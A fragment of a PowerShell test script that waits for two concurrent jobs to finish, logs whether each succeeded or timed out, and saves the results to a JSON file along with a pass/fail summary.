    $ws4Status = Wait-LRComplete $ws4 $aid_ws4 300
    if ($ws4Status -and $ws4Status.status -eq 'Succeeded') {
        $ws4Out = Get-LROutput $aid_ws4 0
        Log-Result "S6_T4_CONCURRENT_WS4" $ws4Out "SUCCESS"
    } else {
        $errState = if ($ws4Status) { $ws4Status.status } else { 'TIMEOUT' }
        Log-Result "S6_T4_CONCURRENT_WS4" "STATUS=$errState" "FAILED"
    }
}
if ($aid_ws2) {
    $ws2Status = Wait-LRComplete $ws2 $aid_ws2 300
    if ($ws2Status -and $ws2Status.status -eq 'Succeeded') {
        $ws2Out = Get-LROutput $aid_ws2 0
        Log-Result "S6_T5_CONCURRENT_WS2" $ws2Out "SUCCESS"
    } else {
        $errState = if ($ws2Status) { $ws2Status.status } else { 'TIMEOUT' }
        Log-Result "S6_T5_CONCURRENT_WS2" "STATUS=$errState" "FAILED"
    }
}

########################################################################
# SAVE RESULTS
########################################################################
Write-Output ""
Write-Output "=== SAVING RESULTS ==="
$results | ConvertTo-Json -Depth 5 | Set-Content 'C:\Users\akefa\.claude\plans\iter10_iter4_results.txt' -Encoding UTF8
Write-Output "SAVED: C:\Users\akefa\.claude\plans\iter10_iter4_results.txt"
$totalTests = $results.Keys.Count
$passed = ($results.Values | Where-Object { $_.Status -match 'SUCCESS|UPLOADED|UPDATED' }).Count
$failed = $totalTests - $passed
Write-Output "TOTAL TESTS: $totalTests"
Write-Output "PASSED: $passed FAILED: $failed"

Write-Output ""
Write-Output "=== ITER4 COMPLETE ==="
